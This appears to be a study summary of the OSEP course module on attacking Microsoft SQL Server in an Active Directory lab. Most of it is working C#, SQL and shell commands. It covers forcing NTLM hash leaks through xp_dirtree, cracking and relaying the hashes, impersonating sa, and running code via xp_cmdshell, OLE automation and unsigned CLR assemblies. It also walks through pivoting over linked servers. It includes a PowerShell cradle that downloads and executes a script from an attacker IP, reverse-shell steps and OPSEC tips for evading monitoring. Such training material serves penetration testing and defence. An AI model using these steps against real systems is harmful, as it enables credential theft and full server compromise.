# Microsoft SQL Attacks — OSEP Detailed Summary

## Core Concept

Databases are ubiquitous and often contain high-value data, making them prime targets. This module focuses on **Microsoft SQL (MS SQL)** because it is typically integrated with Active Directory. The attack chain progresses from **enumeration → authentication → privilege escalation → code execution → pivoting via linked servers**. The techniques also apply to SQL injection vulnerabilities, allowing compromise of internal SQL servers directly from a perimeter web server.

**Key assumption**: You start with an unprivileged domain user on a compromised workstation/server and want to compromise the SQL server's host OS and beyond.

---

## 1. MS SQL Enumeration

### Network Scan (Traditional)
- MS SQL default port: **TCP 1433**
- Named instances may use **non-default ports**
- Nmap scan can be quick but noisy

### SPN Enumeration (Discreet — AD Environment)
When MS SQL runs under a domain service account, it registers a **Service Principal Name (SPN)** in Active Directory linking the service account to the SQL server and its Windows host.

**Using native `setspn`:**
```cmd
setspn -T corp1 -Q MSSQLSvc/*
```
Output example:
```
CN=SQLSvc,OU=Corp1ServiceAccounts,OU=Corp1Users,DC=corp1,DC=com
        MSSQLSvc/appsrv01.corp1.com:1433
        MSSQLSvc/appsrv01.corp1.com:SQLEXPRESS
        MSSQLSvc/DC01.corp1.com:1433
        MSSQLSvc/DC01.corp1.com:SQLEXPRESS
```
- `-T` = domain
- `-Q` = wildcard SPN query

**Using PowerShell (`GetUserSPNs.ps1` from `C:\Tools`):**
```powershell
. .\GetUserSPNs.ps1
```
- Returns SPN, Name, SAMAccountName, MemberOf, PasswordLastSet
- Reveals the **service account context** — e.g., `SQLSvc` is a member of `CN=Administrators,CN=Builtin` (local admin on both SQL hosts)

### OSEP Key Takeaways
- SPN enumeration is discreet and reveals:
  - Hostname + port for every Kerberos-integrated SQL server in the domain
  - Service account used (and its group memberships → privilege level)
- A SQL service account that is a local admin on multiple hosts = high-value target for relay attacks
- In the lab, `SQLSvc` is local admin on both `dc01` and `appsrv01` — this becomes critical later

---

## 2. MS SQL Authentication

### Two-Stage Authentication Model
1. **Login stage**: either SQL server login (local account) OR Windows account-based authentication (Kerberos, TGS ticket)
2. **User mapping stage**: login is mapped to a database user account
   - `sa` login → `dbo` user → `sysadmin` role
   - Login with no mapping → `guest` user → `public` role

### Roles
- `sysadmin` = SQL server administrator
- `public` = low-privilege default

### Windows Authentication via Kerberos
- If AD-integrated, any domain user can authenticate **without a password** (Kerberos TGS)
- `Builtin\Users` has access by default; `Domain Users` is a member of `Builtin\Users` → **any domain account has access**

### C# Authentication Proof of Concept
```csharp
using System;
using System.Data.SqlClient;

namespace SQL
{
    class Program
    {
        static void Main(string[] args)
        {
            String sqlServer = "dc01.corp1.com";
            String database = "master";
            String conString = "Server = " + sqlServer + "; Database = " + database + "; Integrated Security = True;";
            SqlConnection con = new SqlConnection(conString);
            try
            {
                con.Open();
                Console.WriteLine("Auth success!");
            }
            catch
            {
                Console.WriteLine("Auth failed");
                Environment.Exit(0);
            }
            con.Close();
        }
    }
}
```
- `master` = always-present default database
- `Integrated Security = True` = Windows/Kerberos auth (no password)
- Compile as Release x64

### Enumerating Login, User, and Roles
```csharp
String querylogin = "SELECT SYSTEM_USER;";
SqlCommand command = new SqlCommand(querylogin, con);
SqlDataReader reader = command.ExecuteReader();
reader.Read();
Console.WriteLine("Logged in as: " + reader[0]);
reader.Close();
```
- `SYSTEM_USER` = current SQL login
- `USER_NAME()` = mapped database user
- `IS_SRVROLEMEMBER('public')` = boolean role membership check

**Important**: Always call `reader.Close()` before issuing the next query, or the connection blocks.

### Typical Unprivileged Output
```
Auth success!
Logged in as: corp1\offsec
Mapped to the user: guest
User is a member of public role
User is NOT a member of sysadmin role
```
- Low privilege, but **we have SQL command execution without any password**

### OSEP Key Takeaways
- Windows authentication = passwordless SQL access for any domain user
- Enumerate: `SYSTEM_USER`, `USER_NAME()`, `IS_SRVROLEMEMBER('<role>')`
- Always close `SqlDataReader` before next query
- Default access is `guest` + `public` — limited but real

---

## 3. UNC Path Injection

### Concept
Force the SQL server to connect to an SMB share you control → the connection includes **NTLM authentication** → capture the **Net-NTLM (NTLMv2) hash** of the service account. Then either **crack** it or **relay** it.

### xp_dirtree
- Undocumented stored procedure that lists files in a folder
- Accepts a **UNC path** as target (not just local paths)
- Format: `\\hostname\folder\file`
- **Key**: if hostname is an **IP address**, Windows reverts to **NTLM** instead of Kerberos

### C# Payload
```csharp
String query = "EXEC master..xp_dirtree \"\\\\192.168.119.120\\test\";";
SqlCommand command = new SqlCommand(query, con);
SqlDataReader reader = command.ExecuteReader();
reader.Close();
```
- Backslashes escaped for both SQL and C# strings

**Other procedures** can also trigger the connection if `xp_dirtree` is removed for security.

### Capturing with Responder
```bash
sudo responder -I tap0
```
- Shut down Samba (Visual Studio share) first
- Responder poisons LLMNR/NBT-NS/DNS and captures NTLMv2

**Captured output:**
```
[SMB] NTLMv2-SSP Client   : 192.168.120.5
[SMB] NTLMv2-SSP Username : corp1\SQLSvc
[SMB] NTLMv2-SSP Hash     : SQLSvc::corp1:00031db3ed40602b:A05501E7450025CF27120CE89BAF1C6E:0101000000...
```

### NTLM vs Net-NTLM
- **NTLM hash** = local password storage (used for pass-the-hash)
- **Net-NTLM (NTLMv2)** = challenge/response over the network — **cannot be used for pass-the-hash**, but can be **cracked** (same clear-text password) or **relayed**
- Relay back to the **same host** using the same protocol was blocked by Microsoft in 2008

### Cracking with Hashcat
```bash
hashcat -m 5600 hash.txt dict.txt --force
```
- `-m 5600` = NetNTLMv2
- `--force` = needed inside VM (no physical GPU detected)
- Result: password `lab` for `SQLSvc`

**Since `SQLSvc` is local admin on `dc01` and `appsrv01`, we now have access to both.**

### OSEP Key Takeaways
- `xp_dirtree` + Responder = fast Net-NTLM capture
- IP address in UNC → forces NTLM (not Kerberos)
- Weak service account password → crack → full OS compromise
- Net-NTLM ≠ NTLM — cannot pass-the-hash, but can crack or relay

---

## 4. Relay My Hash

### Concept
Relay the captured Net-NTLM hash to a **different** host instead of cracking it. If the service account is local admin on the relay target → **code execution without cracking**.

### Prerequisites
- **SMB signing must NOT be enabled** on the relay target
  - SMB signing is enabled by default **only on domain controllers**
- The relayed account must be local admin on the target
- Cannot relay back to the origin host on the same protocol

### Scenario
- Capture Net-NTLM from `dc01` (SQL server)
- Relay to `appsrv01` (also has SQL server, same service account, local admin)
- Result: code execution on `appsrv01`

### Setup
```bash
sudo apt install python3-impacket
```

**Base64-encode the PowerShell download cradle:**
```powershell
pwsh
$text = "(New-Object System.Net.WebClient).DownloadString('http://192.168.119.120/run.txt') | IEX"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($text)
$EncodedText = [Convert]::ToBase64String($bytes)
```

**Launch ntlmrelayx:**
```bash
sudo impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.120.6 -c 'powershell -enc <base64>'
```
- `--no-http-server` = don't start HTTP server
- `-smb2support` = SMBv2 (SMBv1 disabled on Server 2019)
- `-t` = relay target (appsrv01)
- `-c` = command to execute

**Start Metasploit handler** (multi/handler) to catch the reverse shell.

**Trigger the attack** by running the C# `xp_dirtree` payload from the Windows 10 client.

**Relay output:**
```
[*] SMBD-Thread-3: Connection from CORP1/SQLSVC@192.168.120.5 controlled, attacking target smb://192.168.120.6
[*] Authenticating against smb://192.168.120.6 as CORP1/SQLSVC SUCCEED
```

**Meterpreter catches the shell:**
```
[*] Meterpreter session 1 opened (192.168.119.120:443 -> 192.168.120.6:49678)
```

### OSEP Key Takeaways
- ntlmrelayx + SMB signing disabled = no cracking needed
- Domain controllers block SMB relay (signing on by default)
- Shared service accounts across hosts = relay opportunity
- Net-NTLM relay is a high-impact, low-privilege path to OS code execution

---

## 5. MS SQL Escalation — Impersonation

### EXECUTE AS
Two variants:
- `EXECUTE AS LOGIN = 'sa'` — login-level impersonation
- `EXECUTE AS USER = 'dbo'` — user-level impersonation (within a database)

**Requires explicit `IMPERSONATE` permission** — not default, but admins may misconfigure.

### Enumerating Login Impersonation
```sql
SELECT distinct b.name FROM sys.server_permissions a
INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE'
```
- `sys.server_permissions` = permission info
- `sys.server_principals` = login info
- `grantor_principal_id` / `principal_id` = join fields
- Returns logins that **allow** impersonation (not who can impersonate them)

**C# implementation:**
```csharp
String query = "SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE';";
SqlCommand command = new SqlCommand(query, con);
SqlDataReader reader = command.ExecuteReader();
while(reader.Read() == true)
{
    Console.WriteLine("Logins that can be impersonated: " + reader[0]);
}
reader.Close();
```

**Output:**
```
Logins that can be impersonated: sa
```

### Impersonating SA
```csharp
String executeas = "EXECUTE AS LOGIN = 'sa';";
command = new SqlCommand(executeas, con);
reader = command.ExecuteReader();
reader.Close();
```
**Verification:**
```
Before impersonation
Executing in the context of: corp1\offsec
After impersonation
Executing in the context of: sa
```

### User-Level Impersonation (msdb → dbo)
**Two prerequisites:**
1. Impersonation granted to our user for a user with sysadmin role
2. The database must have the **TRUSTWORTHY** property set
   - Only `msdb` has this by default
   - `dbo` in `msdb` has sysadmin role

```csharp
String executeas = "use msdb; EXECUTE AS USER = 'dbo';";
command = new SqlCommand(executeas, con);
reader = command.ExecuteReader();
reader.Close();
```
**Verification:**
```
Before impersonation
Executing in the context of: guest
After impersonation
Executing in the context of: dbo
```

### OSEP Key Takeaways
- `EXECUTE AS LOGIN` → login-level, gives sysadmin if impersonating `sa`
- `EXECUTE AS USER` → database-level, needs TRUSTWORTHY database (`msdb` default)
- Enumerate impersonation with `sys.server_permissions` + `sys.server_principals`
- Impersonation misconfigurations = easy privilege escalation
- Switch to `msdb` before `EXECUTE AS USER = 'dbo'`

---

## 6. Getting Code Execution

### xp_cmdshell
- Spawns Windows command shell, executes string, returns output
- **Disabled by default** since SQL 2005
- `sysadmin` can re-enable via `sp_configure`

```csharp
String impersonateUser = "EXECUTE AS LOGIN = 'sa';";
String enable_xpcmd = "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;";
String execCmd = "EXEC xp_cmdshell whoami";
```
- `RECONFIGURE` applies the setting
- Output: `corp1\sqlsvc`

### OLE Automation (sp_OACreate / sp_OAMethod)
**Alternative when xp_cmdshell is monitored/removed.**

**sp_OACreate prototype:**
```
sp_OACreate { progid | clsid } , objecttoken OUTPUT [ , context ]
```
- Instantiates an OLE object (e.g., `wscript.shell`)
- Stores handle in local variable (`DECLARE @myshell INT`)

**sp_OAMethod prototype:**
```
sp_OAMethod objecttoken , methodname [ , returnvalue OUTPUT ] [ , [ @parametername = ] parameter [ OUTPUT ] [ ...n ] ]
```
- Calls a method on the OLE object (e.g., `run`)

**Full C# payload:**
```csharp
String impersonateUser = "EXECUTE AS LOGIN = 'sa';";
String enable_ole = "EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;";
String execCmd = "DECLARE @myshell INT; EXEC sp_oacreate 'wscript.shell', @myshell OUTPUT; EXEC sp_oamethod @myshell, 'run', null, 'cmd /c \"echo Test > C:\\Tools\\file.txt\"';";
```
- Must **stack queries** because `@myshell` is local scope
- Output cannot be retrieved (local scope) — use xp_cmdshell if you need output
- Verify: `type \\dc01\c$\Tools\file.txt` → `Test`

### Custom Assemblies (Managed Code)
**Concept**: If database has `TRUSTWORTHY`, import a managed DLL via `CREATE ASSEMBLY` and execute its methods.

**Step 1 — Create Class Library (.NET Framework) with a SqlProcedure:**
```csharp
using System;
using Microsoft.SqlServer.Server;
using System.Data.SqlTypes;
using System.Diagnostics;

public class StoredProcedures
{
    [Microsoft.SqlServer.Server.SqlProcedure]
    public static void cmdExec (SqlString execCommand)
    {
        Process proc = new Process();
        proc.StartInfo.FileName = @"C:\Windows\System32\cmd.exe";
        proc.StartInfo.Arguments = string.Format(@" /C {0}", execCommand);
        proc.StartInfo.UseShellExecute = false;
        proc.StartInfo.RedirectStandardOutput = true;
        proc.Start();

        SqlDataRecord record = new SqlDataRecord(new SqlMetaData("output", System.Data.SqlDbType.NVarChar, 4000));
        SqlContext.Pipe.SendResultsStart(record);
        record.SetString(0, proc.StandardOutput.ReadToEnd().ToString());
        SqlContext.Pipe.SendResultsRow(record);
        SqlContext.Pipe.SendResultsEnd();

        proc.WaitForExit();
        proc.Close();
    }
};
```
- `[SqlProcedure]` marks method as stored procedure
- `SqlContext.Pipe.SendResults*` returns output to caller
- `RedirectStandardOutput = true` captures output

**Step 2 — Enable CLR:**
```sql
use msdb
EXEC sp_configure 'show advanced options',1
RECONFIGURE
EXEC sp_configure 'clr enabled',1
RECONFIGURE
EXEC sp_configure 'clr strict security', 0
RECONFIGURE
```
- `clr enabled` = disabled by default
- `clr strict security` = SQL 2017+ mitigation (signed assemblies only) — disable it

**Step 3 — Import and create procedure:**
```sql
CREATE ASSEMBLY myAssembly FROM 'C:\tools\cmdExec.dll' WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE [dbo].[cmdExec] @execCommand NVARCHAR (4000) AS EXTERNAL NAME [myAssembly].[StoredProcedures].[cmdExec];
EXEC cmdExec 'whoami'
```
- `PERMISSION_SET = UNSAFE` = allows unsigned .NET code
- Windows Server 2019 blocks SMB UNC paths without auth — must copy DLL to disk (or use hex)

**Step 4 — Fileless alternative (embed hex):**
Convert DLL to hex with PowerShell:
```powershell
$assemblyFile = "\\192.168.119.120\visualstudio\Sql\cmdExec\bin\x64\Release\cmdExec.dll"
$stringBuilder = New-Object -Type System.Text.StringBuilder 
$fileStream = [IO.File]::OpenRead($assemblyFile)
while (($byte = $fileStream.ReadByte()) -gt -1) {
    $stringBuilder.Append($byte.ToString("X2")) | Out-Null
}
$stringBuilder.ToString() -join "" | Out-File c:\Tools\cmdExec.txt
```
Then:
```sql
CREATE ASSEMBLY my_assembly FROM 0x4D5A900..... WITH PERMISSION_SET = UNSAFE;
```
- No DLL written to disk on target
- Must `DROP PROCEDURE` then `DROP ASSEMBLY` before re-importing

### OSEP Key Takeaways
- **xp_cmdshell** → simplest, but monitored/disabled by default
- **sp_OACreate/sp_OAMethod** → alternative, no output retrieval, must stack queries
- **Custom assemblies** → full managed code, requires TRUSTWORTHY DB + CLR enabled + clr strict security disabled
- **Hex-embedded assembly** → fileless code execution
- All three run as the SQL service account (`corp1\sqlsvc`)
- Use PowerShell download cradle (base64-encoded) for reverse shells

---

## 7. Linked SQL Servers

### Concept
Multiple SQL servers can be **linked** so a query on one server fetches data or performs actions on another. If the link uses a **specific SQL login** with `sysadmin` role membership, low-privilege access on the local server → **sysadmin on the linked server**.

### Enumerating Linked Servers
```sql
EXEC sp_linkedservers;
```
- No arguments required, no special privileges
- Returns list of linked servers

**C# output:**
```
Auth success!
Linked SQL server: APPSRV01\SQLEXPRESS
Linked SQL server: DC01
```

### Querying via OPENQUERY
```sql
select version from openquery("dc01", 'select @@version as version')
```
- `OPENQUERY(linked_server, query)` runs the query on the linked server
- Escape double quotes in C# strings

### Discovering Security Context
```sql
select mylogin from openquery("dc01", 'select SYSTEM_USER as mylogin')
```
**Output:**
```
Executing as the login corp1\offsec on APPSRV01
Executing as the login sa on DC01
```
- Local: unprivileged domain user
- Linked: **sa** — full sysadmin on the remote server

### Executing Code on Linked Server
**Problem**: `OPENQUERY` does not support stored procedures.

**Solution**: Use `AT` keyword — specifies which linked server executes the query.
```sql
EXEC ('sp_configure ''show advanced options'', 1; reconfigure;') AT DC01
```
- **Single quotes must be doubled** for SQL escaping
- Each additional link hop doubles the quote count

**Enable and execute xp_cmdshell on linked server:**
```sql
EXEC ('sp_configure ''show advanced options'', 1; reconfigure;') AT DC01
EXEC ('sp_configure ''xp_cmdshell'', 1; reconfigure;') AT DC01
EXEC ('xp_cmdshell ''powershell -enc <base64>''') AT DC01
```

**RPC Out requirement:**
- `RECONFIGURE` on remote requires **RPC Out** enabled on the link
- Not on by default, but commonly set
- If disabled, sysadmin can enable: `sp_serveroption`

### OSEP Key Takeaways
- `sp_linkedservers` → enumerate links (no privileges needed)
- `OPENQUERY("server", 'query')` → run SELECT queries (no stored procs)
- `EXEC ('query') AT server` → run anything including stored procs
- Security context depends on how the link was configured (specific login vs dynamic)
- `sysadmin` on linked server → xp_cmdshell → code execution
- **RPC Out** must be enabled for `RECONFIGURE` over the link
- Quote escaping: double single quotes per hop

---

## 8. Come Home To Me — Nested Links & Privilege Escalation

### Concept
Links are **not bidirectional by default**, but nested links can still elevate privileges on the **local** server via a round trip.

### Discovering Nested Links
```sql
EXEC ('sp_linkedservers') AT DC01
```
**Output:**
```
Linked SQL server: APPSRV01
Linked SQL server: DC01\SQLEXPRESS
```
- `dc01` has a link back to `appsrv01`

### Following the Round Trip
Use `OPENQUERY` twice:
```sql
select mylogin from openquery("dc01", 'select mylogin from openquery("appsrv01", ''select SYSTEM_USER as mylogin'')')
```
**Output:**
```
Executing as login: sa
```
- Started as `corp1\offsec`
- Followed link `appsrv01 → dc01` (becomes `sa`)
- Followed nested link `dc01 → appsrv01` (stays `sa`)
- **Now `sysadmin` on `appsrv01`**

### Executing Code via Nested Links
Use `AT` twice:
```sql
EXEC ('EXEC (''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT appsrv01') AT dc01
```
- Each nested link doubles the single-quote count (2 → 4 → 8 → ...)

**Then execute xp_cmdshell** on `appsrv01` through the nested path, catching reverse Meterpreter shell.

### OSEP Key Takeaways
- Links are not bidirectional by default, but nested links may still create round trips
- `AT` keyword syntax works through nested links
- Quote escaping gets messy fast — count carefully (doubles per hop)
- Round trip can escalate privileges on the **original** server (e.g., `appsrv01` → `dc01` → `appsrv01` as `sa`)
- If no other privesc path exists, bidirectional link abuse = local privilege escalation

---

## 9. Tools Referenced

| Tool | Description |
|------|-------------|
| **setspn** | Native Windows SPN enumeration |
| **GetUserSPNs.ps1** | PowerShell SPN enumeration (in `C:\Tools`) |
| **Responder** | Net-NTLM capture (LLMNR/NBT-NS/DNS poisoning) |
| **Hashcat** (`-m 5600`) | Net-NTLMv2 cracking |
| **Impacket ntlmrelayx** | Net-NTLM relay + code execution |
| **PowerUpSQL** | PowerShell automation of all SQL attacks |
| **DAFT** | C# Database Audit Framework & Toolkit |
| **ESC (Evil SQL Client)** | C# prebuilt for MSBuild — bypasses App Whitelisting |

---

## OSEP Exam-Relevant Checklist — MS SQL Attacks

### Enumeration
- `setspn -T <domain> -Q MSSQLSvc/*`
- `GetUserSPNs.ps1`
- Identify service account + group memberships (is it local admin on multiple hosts?)

### Authentication
- Windows auth via Kerberos = **passwordless** access for any domain user
- `SELECT SYSTEM_USER` → SQL login
- `SELECT USER_NAME()` → mapped user
- `IS_SRVROLEMEMBER('public')` / `'sysadmin'`

### UNC Path Injection
- `EXEC master..xp_dirtree "\\<kali-ip>\share";`
- Responder captures Net-NTLMv2
- Hashcat `-m 5600` to crack
- Net-NTLM ≠ NTLM (cannot pass-the-hash)

### Net-NTLM Relay
- Check SMB signing disabled (default only on DCs)
- Shared service accounts across hosts
- `impacket-ntlmrelayx --no-http-server -smb2support -t <target> -c '<cmd>'`
- Base64-encode PowerShell cradle (`-enc`)

### Privilege Escalation
- Enumerate impersonation via `sys.server_permissions` + `sys.server_principals`
- `EXECUTE AS LOGIN = 'sa'`
- `use msdb; EXECUTE AS USER = 'dbo'` (needs TRUSTWORTHY)

### Code Execution
- `xp_cmdshell`: enable via `sp_configure` + `RECONFIGURE`
- `sp_OACreate` + `sp_OAMethod`: alternative, no output
- Custom assembly: TRUSTWORTHY DB + `clr enabled` + `clr strict security = 0`
- Hex-embed DLL in `CREATE ASSEMBLY` for fileless

### Linked Servers
- `EXEC sp_linkedservers`
- `OPENQUERY("server", 'query')` — SELECT only
- `EXEC ('query') AT server` — anything
- Check security context: `select SYSTEM_USER` via link
- RPC Out required for `RECONFIGURE` over link
- Nested links: double the single quotes per hop
- Bidirectional round trip = local privilege escalation

### OPSEC Notes
- SPN enumeration is discreet (AD query, not network scan)
- Kerberos auth = no password in logs
- Net-NTLM capture via Responder may trigger alerts (LLMNR poisoning)
- xp_cmdshell is heavily monitored — prefer `sp_OACreate` or custom assembly
- Custom assembly with hex-embedded DLL = no disk artifact
- Linked server queries may be logged on both servers
